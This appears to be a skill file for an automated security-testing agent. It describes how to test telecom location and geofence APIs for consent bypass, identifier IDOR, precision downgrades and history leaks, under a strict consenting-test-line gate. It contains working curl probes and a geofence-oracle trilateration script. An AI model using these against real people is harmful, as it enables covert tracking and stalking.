---
name: location-services
category: telecom
description: Executable procedure to prove a location or geofence API discloses another line's precise or coarse position without valid consent, covering LBS endpoints, consent-state bypass, device and line identifier substitution, precision downgrades, tracking correlation and the chain to stalking-grade impact, with the rule that only consenting test accounts are ever located.
depends_on: [carrier-api-misconfig]
---

# Location service abuse

Location is the most harmful data class in telecom. A leaked message is an embarrassment; a
leaked position is a safety event, because it is real-time, physical, and often enough to find a
person. The class is not about radio or GPS accuracy. It is about three decisions the server
makes on every locate call: who may locate whom, how precise the answer may be, and what consent
record justifies it. A finding exists when any of the three is decided by the caller, a stale
copy, or a token whose only protection is that nobody guessed it.

The procedure produces four artifacts: the location surface map with its identifiers and
consent model; the authorization matrix across principals, consent states and identifiers; the
measured disclosure (a coordinate, a precision tier, a history, or a boolean oracle that yields
one); and the named missing control with the impact it exposes. A response that contains a
latitude is not yet a finding; a response that contains another principal's latitude while the
consent record says no is.

Adjacent skills own the neighbouring surfaces. Object-level authorization and enumeration
discipline are `idor`; the session and reset chain that follows a located line is
`account-takeover`; network-side APIs and their authentication are `carrier-api-misconfig`. This
skill tests the location and geofence decision path end to end, from the consent record to the
delivered coordinate.

## Privacy gate: only consenting test accounts and program test lines

Location data about a real person is not a test resource, and the harm of a mistake is not
recoverable. Run this gate before the first locate request and keep it for the whole engagement.

1. Two test principals are required: a requester A and a subject B, each bound to a
   program-provided test line or test device. B's owner has given recorded consent for the
   engagement; the record names the line or device, the owner, the engagement reference, the
   locate budget and the test area.
2. Never locate a real subscriber, employee, executive, journalist, or a line found in recon, a
   leak, a support ticket or a public directory. Never use a real IMEI, IMSI, MSISDN or device
   identifier from any source other than the program test inventory.
3. The subject is a test line or device, not a person. Never locate a phone a real person carries,
   even briefly and even if the API would answer.
4. Geofences are created only around the program test area, a designated lab or office, or
   coordinates the program supplied. Never around a home, school, workplace or other real address.
5. History and tracking tests use the test subject's own trail. Do not derive a pattern-of-life
   for a real person, and do not correlate test data with public records to identify anyone.
6. State the request budget first: ten locate calls per hypothesis, forty per engagement, at most
   three concurrent calls, and thirty created geofences. Stop at the budget and write the counts.
7. Mask coordinates in the report to three decimal places and record the precision tier; keep the
   full value only in the recorded fact. If a response is clearly not the test subject's, stop and
   record the event without retaining the value.
8. Restore consent, sharing, geofences and subscriptions at the end, and say in the evidence that
   you did.

The standard for this class is strict: the disclosure must be another principal's location, not
your own line, and the consent record must say the access was not authorized. A location of your
own test line is a baseline measurement, never the finding.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you see |
|---|---|---|
| Horizontal IDOR on line or device | "The identifier is bound to the caller's account" | A foreign `lineId`, `msisdn` or `deviceId` returns a coordinate |
| Consent not checked at locate time | "The sharing decision is enforced by the API" | Consent is absent or revoked in the record, yet the call answers |
| Stale shadow consent | "The check reads the live consent state" | A cached or denormalised flag still says granted after revocation |
| Scope not purpose-limited | "Consent is for this purpose and this duration" | A one-shot grant powers continuous tracking |
| Family or child scope crosses | "Family sharing is bounded by the plan" | A delegated role locates a line outside the plan |
| Self-asserted device identity | "The device identifier identifies the device" | A caller-supplied IMEI, IMSI or GUID is trusted as proof of the device |
| Number normalization split | "One canonical identifier is checked" | A format variant reaches another line or skips the consent check |
| Coarse entitlement, precise answer | "The caller is entitled to a coarse tier" | The response has more decimals or a smaller accuracy radius than allowed |
| Alternate route returns precise | "The versioned route enforces the tier" | A legacy path, parameter or header yields precise coordinates |
| Geofence on a foreign line | "Creating a geofence requires sharing" | A geofence subscription is created for a line the caller does not control |
| Event delivered to the wrong watcher | "Events go only to authorized watchers" | An enter or exit event reaches an account outside the share |
| Geofence as a boolean oracle | "A geofence only reports inside or outside" | Repeated probes with different centers or radii recover the position without a coordinate |
| History IDOR | "Only the owner reads the trail" | A history endpoint returns another principal's points |
| Retention and export leak | "Old locations are deleted or scoped" | An export, archive or admin view holds a trail that the live API hides |
| Share link as capability | "The share token is scoped and expiring" | Possession of the link is the only authorization; it never expires |
| Coarse cell data correlated | "Cell identifiers are not location" | Cell, LAC or timing data plus timestamps clusters into home and work |
| Retired locate endpoint | "The old route is gone" | A deprecated endpoint still answers with the old, weaker check |

## Attack surface

**Application**: family locator and sharing pages, location and locate endpoints, geofence create
and list, history and export, device finder, consent settings, share links, support consoles.

**Telecom and network**: carrier location retrieval and geofence subscription APIs, network
exposure APIs in the CAMARA style, cell and network information endpoints; emergency and
lawful-intercept surfaces are strictly out of scope.

**Identity and data**: line, subscriber and device identifiers; consent ids and scopes; accuracy
and granularity parameters; the test device coordinate fixture used as ground truth; the audit
log of who located whom.

## Decision tree

```
You have a requester account A, a consenting subject B and a test area.
|
+- Can A locate B while B's consent record says no?
|  +- Yes -> Test 3 consent matrix; the disclosure is the finding
|  +- No  -> continue
|
+- Can A locate a third consenting test line C by substituting its identifier?
|  +- Yes -> Test 4 identifier matrix; IDOR path
|  +- No  -> continue
|
+- Does A receive more precision than its tier allows?
|  +- Precise in a coarse request or a legacy route -> Test 5
|  +- Correct tier -> continue
|
+- Is B's location recoverable without a coordinate?
|  +- Geofence inside/outside probes -> Test 6 oracle
|  +- History endpoint returns points   -> Test 7
|  +- Share link or device finder      -> Test 8
|
+- Then the impact: whose safety, whose pattern of life, what duration.
   -> chain table and evidence bar.
```

## Test 1: Map the location surface and the consent model before locating anyone

Read the recorded traffic and the client bundle first. Write down the identifier set, the locate
endpoint, the granularity values, the consent states, and the history and geofence surfaces; the
map decides which test is possible.

```bash
# Read the caller's own entitlement and consent model. No subject is located here.
B="https://app.example.test"
curl -sS -D /tmp/loc-cap.h -o /tmp/loc-cap.b \
  "$B/api/v1/location/capabilities" -H "Authorization: Bearer $TOKEN_A"
sed -n '1,20p' /tmp/loc-cap.h; python3 -m json.tool < /tmp/loc-cap.b
```

Record fields that describe authorization rather than geography: `canLocate`,
`granularity`, `consent_state`, `expires_at`, `share_id`, `accuracy`, `allowed_purposes`. A
capability document that lists a precise tier the UI never uses is a candidate for Test 5.

```python
#!/usr/bin/env python3
# List location, consent and geofence calls in a HAR with authorization fields.
# Usage: python3 har_location_flow.py capture.har
import json, sys

PATHS = ("location", "locate", "geofence", "consent", "share", "device", "family",
         "history", "track", "position", "cell")
FIELDS = ("consent", "scope", "granularity", "accuracy", "expires", "share", "owner",
          "canlocate", "can_locate", "purpose", "line", "device", "subscriber", "status")

def rows(path):
    doc = json.load(open(path, encoding="utf-8"))
    for e in doc.get("log", {}).get("entries", []):
        req = e.get("request", {})
        url = req.get("url", "")
        if not any(h in url.lower() for h in PATHS):
            continue
        body = (e.get("response", {}).get("content", {}) or {}).get("text", "") or ""
        try:
            data = json.loads(body)
            keys = [k for k in data if any(s in k.lower() for s in FIELDS)] if isinstance(data, dict) else []
        except ValueError:
            keys = []
        yield req.get("method", "?"), url.split("?")[0], e.get("response", {}).get("status"), keys

if __name__ == "__main__":
    for i, r in enumerate(rows(sys.argv[1]), 1):
        print(i, r[0], r[1], r[2], ",".join(r[3]))
```

Record the map with `record_fact` (summary: locate endpoint, identifiers, granularity values,
consent states and where authorization is decided; confidence: observed).

## Test 2: Baseline - locate the consenting subject with valid consent

A precise answer without consent is only meaningful if the same request with consent produces a
trustworthy coordinate. Establish that first.

```bash
B="https://app.example.test"
# B grants A a share for the engagement, then A locates B once.
curl -sS -o /tmp/share.b -w "share status=%{http_code}\n" \
  -X POST "$B/api/v1/consent/share" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_B" \
  -d '{"grantee":"account-a","purpose":"testing","duration":"1h"}'
curl -sS -o /tmp/locate.b -w "locate status=%{http_code}\n" \
  -X POST "$B/api/v1/location/locate" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"msisdn":"+15550100002","granularity":"precise"}'
python3 -m json.tool < /tmp/locate.b
```

Compare the returned coordinate with the test device fixture. The comparison needs a distance
and a precision classifier: "close" is not proof and "many decimals" is not precision.

```python
#!/usr/bin/env python3
# Distance and precision classifier for a locate response.
# Usage: python3 loc_check.py response.json fixture.json
import json, math, sys

def km(a, b):
    lat1, lon1, lat2, lon2 = map(math.radians, (a["lat"], a["lon"], b["lat"], b["lon"]))
    h = math.sin((lat2 - lat1) / 2) ** 2 + math.cos(lat1) * math.cos(lat2) * math.sin((lon2 - lon1) / 2) ** 2
    return 2 * 6371 * math.asin(math.sqrt(h))

def tier(lat, lon, accuracy_m):
    decimals = min(len(str(lat).split(".")[-1]), len(str(lon).split(".")[-1]))
    if accuracy_m is not None and accuracy_m >= 1000:
        return "coarse"
    return "precise" if decimals >= 5 or (accuracy_m is not None and accuracy_m <= 100) else "coarse"

if __name__ == "__main__":
    r = json.load(open(sys.argv[1], encoding="utf-8"))
    f = json.load(open(sys.argv[2], encoding="utf-8"))
    lat, lon = float(r["lat"]), float(r["lon"])
    acc = r.get("accuracy_m")
    print(f"distance_km={km({'lat': lat, 'lon': lon}, f):.3f} tier={tier(lat, lon, acc)} "
          f"accuracy_m={acc} decimals={len(str(lat).split('.')[-1])}")
```

Record delivery shape, distance to ground truth, accuracy radius, precision tier, and the
consent id used. Then repeat once with `granularity: "coarse"` and record the difference. That
pair is the baseline for Test 5.

## Test 3: The consent state matrix

Consent is a state machine and the locate endpoint must consult it on every request. Drive the
subject through the states the test facility allows and record status and precision for each:
none, granted, revoked, expired, granted to another principal, granted for another purpose.

```bash
B="https://app.example.test"
# State: granted by B to A, then revoked. Locate after each transition.
curl -sS -o /dev/null -w "grant status=%{http_code}\n" \
  -X POST "$B/api/v1/consent/share" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_B" -d '{"grantee":"account-a","purpose":"testing","duration":"1h"}'
curl -sS -o /tmp/loc-granted.b -w "locate-granted status=%{http_code}\n" \
  -X POST "$B/api/v1/location/locate" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_A" -d '{"msisdn":"+15550100002","granularity":"precise"}'
curl -sS -o /dev/null -w "revoke status=%{http_code}\n" \
  -X DELETE "$B/api/v1/consent/share" -H "Authorization: Bearer $TOKEN_B"
curl -sS -o /tmp/loc-revoked.b -w "locate-revoked status=%{http_code}\n" \
  -X POST "$B/api/v1/location/locate" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_A" -d '{"msisdn":"+15550100002","granularity":"precise"}'
head -c 200 /tmp/loc-granted.b; echo; head -c 200 /tmp/loc-revoked.b; echo
```

The findings are ordered by strength. A locate that answers after the revocation is the strongest
form: the state changed on the server and the request still succeeded. A locate that answers with
no consent ever granted is the same defect measured at the initial state. Expiry is proven only if
the test facility can issue a short grant and the clock passes it, using the facility's own
tooling. Then test scope: a one-hour or testing-purpose grant must not power a continuous
subscription or a family-purpose locate. If the locate request itself accepts `purpose` or
`scope`, the caller chooses its own authorization, which is the defect even with a valid grant.

Record each transition with the request pair, the consent record read back from the server, and
the status and precision of the locate. A consent record that shows revoked while the locate
succeeds is the whole finding.

## Test 4: Identifier substitution and normalization

The locate endpoint accepts an identifier; the check must bind that identifier to the caller.
Provision three consenting test lines: B (the subject), C (a third consenting test line the
caller has no share with) and A's own line for control. Then substitute identifiers one at a
time.

```bash
B="https://app.example.test"
# A's token; identifiers B, C and a nonexistent control. One request each.
for idf in "line:line-b" "line:line-c" "device:device-b" "msisdn:+15550100003" "msisdn:+15550100004"; do
  kind="${idf%%:*}"; val="${idf#*:}"
  curl -sS -o /tmp/loc-$kind.b -w "$idf status=%{http_code}\n" \
    -X POST "$B/api/v1/location/locate" -H "Content-Type: application/json" \
    -H "Authorization: Bearer $TOKEN_A" \
    -d "{\"$kind\":\"$val\",\"granularity\":\"precise\"}"
  head -c 200 /tmp/loc-$kind.b; echo
done
```

Two outcomes matter. If C's identifier returns a coordinate, the finding is horizontal IDOR and
the impact is disclosure to an unrelated principal. If a format variant of B's number returns a
coordinate while the canonical form was blocked by consent, the finding is a normalization split
and the chain is a consent bypass. Variants worth one request each: country-code prefix,
local-format digits, percent-encoded plus, whitespace, and a line-vs-device swap.

The device path needs its own check: a locate request that accepts an IMEI, IMSI or
caller-supplied device GUID is trusting a self-asserted identifier, the same mistake as a GUID
treated as a credential. Test it with the test device only and record whether the server resolves
it to a line or accepts it as proof.

Do not enumerate identifiers. B, C and one nonexistent control separate a missing binding from a
working check. A masked or coarse answer for C is disclosure at that tier; record the tier.

## Test 5: Precision and granularity bypass

Products often sell two tiers: a coarse region for generic features and a precise coordinate for
premium or verified users. The tier decision must be server-side and independent of the request
shape. Test the boundary with the same subject and consent, changing only the request.

```bash
B="https://app.example.test"
# Same subject and consent; request shape varies only.
for spec in \
  'granularity=coarse' \
  'granularity=precise' \
  'granularity=coarse&accuracy=precise' \
  'granularity=coarse&format=wgs84&precision=high' ; do
  curl -sS -o /tmp/tier.b -w "$spec status=%{http_code}\n" \
    -X POST "$B/api/v1/location/locate?$spec" -H "Content-Type: application/json" \
    -H "Authorization: Bearer $TOKEN_A" \
    -d '{"msisdn":"+15550100002","granularity":"coarse"}'
  python3 -m json.tool < /tmp/tier.b | sed -n '1,12p'
done
```

Run the responses through the classifier from Test 2 and compare. A precise coordinate returned
for a coarse-only caller is a precision downgrade, and the proof is the tier comparison: decimals,
accuracy radius, or distance to ground truth. Then try alternate routes: an older API version, a
`/v1` path beside `/v2`, a different `Accept` header, a nested `options: {precision: "high"}`
object, or an internal-only endpoint the bundle still mentions. A tier enforced on one route and
not another is a routing shadow and often the easiest to demonstrate.

Also remove the granularity parameter entirely: a missing value that defaults to precise is a
common defect. Record which request shapes return which tier and which consent scope was active;
the difference between two bodies is the evidence, not a screenshot of one.

## Test 6: Geofence APIs and the boolean location oracle

Geofences answer a different question: is the subject inside a region. Test the direct defects
first - a geofence created on a line the caller does not control, an event delivered outside the
share, a geofence that survives revocation - then test whether the boolean reconstructs a
position.

```bash
B="https://app.example.test"
# Geofence created by A on subject B's line, inside the program test area only.
curl -sS -o /tmp/gf.b -w "create status=%{http_code}\n" \
  -X POST "$B/api/v1/geofences" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"subject":"+15550100002","center":{"lat":51.5000,"lon":-0.1200},"radius_m":500,"notify":"account-a"}'
python3 -m json.tool < /tmp/gf.b
```

A geofence that can be created while B's consent is absent or revoked is the missing
authorization, and the event stream is the output. An event delivered after revocation is stale
state. The payload decides whether the geofence is a tracking primitive by itself: a
coordinate, a region name, a timestamp or only an inside flag.

The oracle is a distance measurement. For a fixed center, ask whether the subject is inside a
radius and bisect the radius: the radius where the answer flips is the distance from that
center, because membership is monotone in radius. Three centers give three distances, and
trilateration recovers the coordinate, inside the test area and within the probe budget.

```python
#!/usr/bin/env python3
# Bounded geofence oracle: distance by radius bisection, then trilateration.
# Test subject and test area only. Usage: python3 gf_oracle.py URL TOKEN SUBJECT
import json, math, sys, urllib.request, urllib.error

C = [(51.4990, -0.1240), (51.5010, -0.1240), (51.4990, -0.1160)]

def inside(url, token, subject, center, radius):
    body = json.dumps({"subject": subject, "center": {"lat": center[0], "lon": center[1]},
                       "radius_m": radius, "notify": "account-a"}).encode()
    req = urllib.request.Request(url + "/api/v1/geofences", data=body, method="POST",
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return bool(json.loads(r.read().decode())["subject_inside"])
    except (urllib.error.HTTPError, ValueError, KeyError):
        return None

def dist(url, token, subject, center, steps=8):
    lo, hi = 0.0, 3000.0
    for _ in range(steps):
        mid = (lo + hi) / 2
        ans = inside(url, token, subject, center, mid)
        if ans is None:
            return None
        lo, hi = (lo, mid) if ans else (mid, hi)
    return (lo + hi) / 2

def xy(lat, lon):
    return (lon + 0.1200) * 111320 * math.cos(math.radians(51.5)), (lat - 51.5) * 110540

def trilat(pts):
    (x1, y1), r1 = pts[0]; (x2, y2), r2 = pts[1]; (x3, y3), r3 = pts[2]
    a, b = 2 * (x2 - x1), 2 * (y2 - y1); c = r1**2 - r2**2 - x1**2 + x2**2 - y1**2 + y2**2
    d, e = 2 * (x3 - x2), 2 * (y3 - y2); f = r2**2 - r3**2 - x2**2 + x3**2 - y2**2 + y3**2
    return (c * e - f * b) / (a * e - d * b), (c * d - a * f) / (b * d - a * e)

if __name__ == "__main__":
    url, token, subject = sys.argv[1], sys.argv[2], sys.argv[3]
    pts = [(xy(*c), dist(url, token, subject, c)) for c in C]
    x, y = trilat(pts)
    print("distances_m=", [round(r, 1) for _, r in pts])
    print("inferred_lat=%.5f inferred_lon=%.5f" % (51.5 + y / 110540, -0.1200 + x / (111320 * math.cos(math.radians(51.5)))))
```

A boolean that tracks the subject's movement is the finding; the reconstructed coordinate is
the impact demonstration. If the API only emits events asynchronously, create one geofence per
probe and read event presence instead, keeping the same count. Record the direct defects and
the oracle separately: the foreign geofence is a clean authorization finding, the oracle is a
design finding.

## Test 7: History, tracking and correlation

A live coordinate is a moment; a history is a life. Test the history endpoint for the same
authorization properties as the live one, then test the tracking subscription, then test what
the stored pattern reveals.

```bash
B="https://app.example.test"
# History for the consenting subject, then the same read as the second test principal.
curl -sS -o /tmp/hist-a.b -w "owner status=%{http_code} bytes=%{size_download}\n" \
  "$B/api/v1/location/history?msisdn=+15550100002&from=2026-11-01&to=2026-11-26" \
  -H "Authorization: Bearer $TOKEN_B"
curl -sS -o /tmp/hist-a2.b -w "requester status=%{http_code} bytes=%{size_download}\n" \
  "$B/api/v1/location/history?msisdn=+15550100002&from=2026-11-01&to=2026-11-26" \
  -H "Authorization: Bearer $TOKEN_A"
python3 - <<'PY'
import json
for name in ("hist-a", "hist-a2"):
    try:
        doc = json.load(open("/tmp/" + name + ".b", encoding="utf-8"))
    except Exception:
        print(name, "unreadable"); continue
    pts = doc.get("points") or doc.get("locations") or doc.get("data") or []
    tiers = sorted({str(p.get("accuracy_m", p.get("accuracy", "?"))) for p in pts})
    print(name, "points=", len(pts), "accuracy_values=", tiers[:5])
PY
```

A requester who reads a history the consent record does not cover is the history disclosure, and
the impact is larger than a single locate because it reconstructs a routine. Check retention and
export next: a history the live API limits to hours is still a privacy finding if an export, an
archive, an admin view or a support console holds months. Those surfaces are often overlooked
and have weaker checks.

The tracking subscription is the continuous form: subscribe to updates, revoke consent and see
whether updates continue. A subscription that survives revocation is the strongest tracking
finding; record the event count after revocation with timestamps, inside the request budget.

Correlation is the impact layer. With the test subject's own trail, show clusters at two
locations across the test window, a regular time pattern, and the home/work inference that
follows. Do this on test data only, and state the method rather than publishing a real
pattern-of-life. Coarse cell data works the same way with cell, LAC and timestamps.

## Test 8: Alternate channels and share links

A share link, device finder, push preview and network API may each reach the same data with a
different check, and the weakest one decides the product.

```bash
B="https://app.example.test"
# Share link created by B, then used without a session and after revocation.
curl -sS -o /tmp/link.b -w "create status=%{http_code}\n" \
  -X POST "$B/api/v1/location/shares" -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_B" -d '{"duration":"1h","scope":"live"}'
curl -sS -o /tmp/share.b -w "anon status=%{http_code} bytes=%{size_download}\n" \
  "$B/api/v1/location/shared?token=$(python3 -c 'import json; print(json.load(open("/tmp/link.b"))["token"])')"
```

Test the link as a capability: does it work with no session, expire, survive the owner's
revocation, and return the owner's precision? A link that never expires and needs no session is a
bearer token for a person's position, and sharing features leak it through messages, referrers and
previews. The device finder is the Test 4 IDOR shape with a weaker check, the push preview is a
location surface if it carries a coordinate or map image, and the network channel may enforce
consent while the consumer API does not. `carrier-api-misconfig` owns the network side; here the
finding is the inconsistency for the same subject.

## Validation

Before the report, all of the following must be true and recorded.

1. The surface map exists: locate endpoint, identifier set, granularity values, consent record
   location and the routes that reach the same data.
2. The baseline with consent is measured: coordinate, distance to ground truth, accuracy radius
   and tier for the test subject.
3. The disclosure is another principal's location, not the caller's own line, and the consent
   record read back from the server says the access was not authorized.
4. The matrix is measured across consent states and identifiers, one bounded request per cell,
   with the exact response for each.
5. The precision claim is quantified against the entitlement: decimals, accuracy radius and
   distance delta between the allowed and received tier.
6. The oracle or history claim is bounded: probe and geofence counts, request budget, and the
   derived position or pattern with its method.
7. The subject is a program-provided line or device with recorded consent, every geofence is in
   the test area, and no real subscriber was located.
8. The negative pair exists: the unmodified request was denied or coarse, the second principal
   was unaffected until the substitution, and consent, shares and geofences are restored.

## False positives

- Locating your own test line is not disclosure. The claim requires a different principal.
- A coarse region or city returned to a caller entitled to coarse is product behavior, not a
  leak. The finding is a tier the caller is not entitled to, or another principal's data.
- A consent grant that works is the control working. The finding is the absent, revoked,
  expired or out-of-scope state.
- A family-plan owner locating a member may be intended by the product. Check the authorization
  model and the plan scope; a line outside the plan is the finding.
- An enterprise administrator locating a company device may be contractually intended. The
  finding is a device or line outside the tenant, or data beyond the consented purpose.
- A 403 on the primary route does not close the class. The legacy route, the alternate header
  or the sibling endpoint may still answer; Test 5 and Test 8 exist for that.
- A geofence you created on your own line is expected. The finding needs a foreign subject, a
  wrong watcher, or survival after revocation.
- An inside/outside answer alone is not a position. The oracle finding needs the reconstructed
  coordinate or movement, with the probe count and method.
- A history that is anonymised, aggregated or rounded to a region may be out of scope. Check
  the granularity before claiming a trail.
- A response that contains a coordinate but no subject identifier may belong to the caller.
  Bind the response to the subject before claiming disclosure.

## Chain to impact

| Chain | Steps | Severity shape |
|---|---|---|
| Missing consent check | Locate succeeds with absent or revoked consent, coordinate and consent record captured | High, direct safety impact |
| Foreign identifier IDOR | Another test principal's line or device returns a coordinate | High when the identifier is not caller-bound |
| Normalization bypass | Format variant skips the consent check while the canonical form is blocked | High, consent bypass |
| Precision downgrade | Coarse entitlement returns a precise coordinate or a smaller accuracy radius | Medium to high, depending on the tier sold |
| Geofence on a foreign line | Subscription created without a share, events delivered to the caller | High, tracking |
| Geofence oracle | Bounded inside/outside probes reconstruct the subject's position | High, tracking without a coordinate API |
| History disclosure | Another principal's trail read, or retention beyond the stated window | High, pattern of life |
| Tracking after revocation | Continuous updates continue after consent is revoked | High, the strongest stale-state form |
| Share link capability | Link with no session, no expiry, or survival after revocation returns live position | High, bearer token for a person |
| Coarse correlation | Cell, LAC and timestamps cluster into home and work | Medium, privacy impact from lower-precision data |
| Channel inconsistency | Consumer API enforces consent, partner or network API does not | High, the weaker channel decides |

## Evidence bar

- The surface map: locate endpoint, identifiers, granularity values, consent record and the
  sibling routes that reach the same data.
- The baseline with consent: coordinate, ground-truth distance, accuracy radius, tier, and the
  consent id used.
- The disclosure raw: the request pair (baseline and bypass), both response bodies, the consent
  record read back from the server, and the subject identifier bound to the response.
- The precision proof: the entitlement, the received tier, the decimal count, the accuracy
  radius and the distance delta.
- The matrix rows: one request per consent state and identifier, with status and body for each,
  and the exact cell that crossed the boundary.
- The oracle or history proof: probe and request counts, the geofence ids used, the derived
  coordinate or pattern and the method that produced it, all on the test subject.
- The authorization record for the test line or device, masked in the report body, with the
  owner, engagement reference and request budget.
- The negative control and the restore: the unmodified request was denied or coarse, the second
  principal was unaffected until the substitution, and consent, shares and geofences are
  restored and verified.

Rejected as evidence: a screenshot of a map pin; a coordinate with no subject binding; your own
line's position; a coarse city returned to a coarse caller; a geofence event on your own line; a
history of anonymised cells presented as a trail; an error implying missing consent with no data
recovered; any test whose subject you cannot attribute to a named owner. Mask coordinates to
three decimals in the report body and keep the full value in the fact.

## Platform execution path

1. `chain-building` with `vulnclass="location-services"` before the first locate for the
   chain skeleton and proof bar; `text` when the name does not resolve, `family="telecom"` for
   the sibling skills.
2. `program_intel` with `action="scope"`, `platform` and `handle` for in-scope location assets
   and bounty eligibility, and `action="detail"` for asset samples. It returns no policy text;
   the test-line consent and request budget come from the program page and are recorded first.
3. `obsidra_test_account` with `action="plan"` and `host` (or `signup_url`) before registration;
   `action="register"` with `max_accounts=2` and `roles` for the requester and subject;
   `action="list"` for ids; `action="reveal"` with `reveal=true` only when a login needs the
   credential; `action="email_check"` with `subject_contains`, `link_regex` or `otp_regex` for a
   fallback code; `action="delete"` at engagement end. Test lines and devices are program-supplied.
4. `traffic_search` with `host`, `contains="location"` or `contains="geofence"` and
   `body_contains="consent"` or `body_contains="msisdn"`, `limit` at most 10, paging with
   `page`; `traffic_get` with the row `id` for the raw pair; `traffic_blob` with the `hash`
   when a body was truncated.
5. `browser_session` with `action="open"`, `action="navigate"` with `url`, `action="checkpoint"`
   around logins, `action="audit_identity"` to confirm the principal, and `action="har"` to
   import a tester HAR into recorded traffic.
6. `recon_run` with `source="wayback"` or `source="commoncrawl"` and `target` for retired
   locate, family-locator and device-finder endpoints; `resume` continues a paged run.
7. `js_pipeline` for granularity values, the precision tier the UI uses, the identifier the
   client sends, and any consent branch that is only a client-side gate.
8. `insert_assets` with one `endpoint` asset per action: `url`, `method`, and `params` shaped as
   `{location: "body"|"query"|"header", name, value, type}`.
9. `record_fact` per verdict: `summary` the conclusion, `detail` the surface map, matrix and
   consent reference, `evidence` one line with status, size and body hash per case, `confidence`
   `observed` or `inferred`, and `facts[]` for batched matrix rows.
10. `report_finding` with `vulnclass="location-services"`, a `name` of class plus endpoint
    within 96 characters, `severity`, `summary`, `evidence`, `description` (root cause, no tool
    narration), `impact`, `remediation`, `asset_ids`, `intent_id` and `traffic_refs` with roles
    `baseline`, `proof`, `verification` and `supporting`.
11. `bind_finding_traffic` with the standalone `finding_id` and verified `traffic_refs`, then
    `get_finding_traffic` and `update_finding_report` with the `evidence_version` read. Run
    `list_findings` or `list_task_findings` before filing, and `honeypot_check` before a
    registration or geofence loop. Use `update_finding_escalation` and
    `confirm_finding_escalation` for a chained hop, and `add_task_hint` to continue elsewhere.

## Corpus basis

The corpus has no direct carrier-location case, so the table cites records whose mechanism
transfers and states what each establishes here.

| Id | What it establishes here |
|---|---|
| `synack-009` | Authorization enforced at a different layer than the caller talks to: the view, the router or the client. A locate endpoint that relies on the hidden UI button is that same wrong-layer check, and Test 1 and Test 4 test the raw endpoint. |
| `synack-036` | Mass assignment on top of an object reference: the UI never sends the field, the binder accepts it. Locate and geofence bodies accept fields the form does not send (`granularity`, `subject`, `notify`), which is Test 5 and Test 6 against the raw endpoint. |
| `vendor-030` | An opaque id treated as a capability: knowledge of the id is the only enforcement, and logs, share links and exports leak it. The share token and the location id in Test 8 are that bearer value. |
| `vendor-016` | Identity asserted by the caller in a field the server treats as proof. A caller-supplied IMEI, IMSI or device GUID is the same mistake; Test 4 asks whether the server resolves it or trusts it. |
| `vendor-013` | An authorization predicate reads a stale shadow copy instead of live state, so the check is satisfiable from the default state. A cached share flag or a stale consent projection is where Test 3 and Test 7 find it. |
| `vendor-021` | The protected rule is not the only route to the same backend: alternate listeners, paths and hostnames reach it too. Test 5's legacy path and Test 8's alternate channel are that routing shadow applied to the location API. |
| `given-004` | A rejected value is still handled before the verdict, so an error is not proof that nothing ran. A locate that returns 404 after resolving the identifier may still have disclosed existence, and Test 4 reads the error path. |
| `synack-057` | A structured field treated as pre-sanitized, with a parser differential inside it. The MSISDN is the same trap, and Test 4's format matrix is that differential applied to the identifier. |
| `given-007` | A single observation is noise; proportionality across repeats is proof. The geofence oracle in Test 6 is the same discipline: a boolean only becomes a position when repeated probes bound it. |

## Pro tips

1. Read the capability response before any locate; the tier and consent fields it advertises are
   what the server thinks it may disclose.
2. Measure the baseline with consent first; without ground truth a coordinate is just two numbers.
3. Test revocation before any exotic bypass. Stale consent state is the most common defect and
   the easiest to prove.
4. Substitute one identifier at a time, with a nonexistent control, to separate a missing binding
   from a parsing difference.
5. Request the coarse tier and read the decimals and accuracy radius, not the label; tiers are
   often only a rounding step in the client.
6. Keep the geofence oracle bounded and in the test area; the claim needs the reconstructed
   position and the probe count, not a live surveillance run.
7. Prefer one foreign identifier to an enumeration; one is a finding, a sweep is an incident.
8. Mask the coordinate in the report, restore every share and geofence, and say so; the next
   tester needs the same test subject.

## Summary

Location abuse is an authorization and consent problem measured in metres. Map the surface and
its consent model, prove the baseline with consent on the test subject, measure the consent and
identifier matrices with bounded requests, quantify precision downgrades, test whether a geofence
boolean reconstructs a position, test history and subscriptions after revocation, and check every
alternate channel that returns the same data. Only consenting test lines or devices are located,
every request is inside a written budget, every coordinate is bound to its subject and masked in
the report, and every share and geofence you changed is restored.
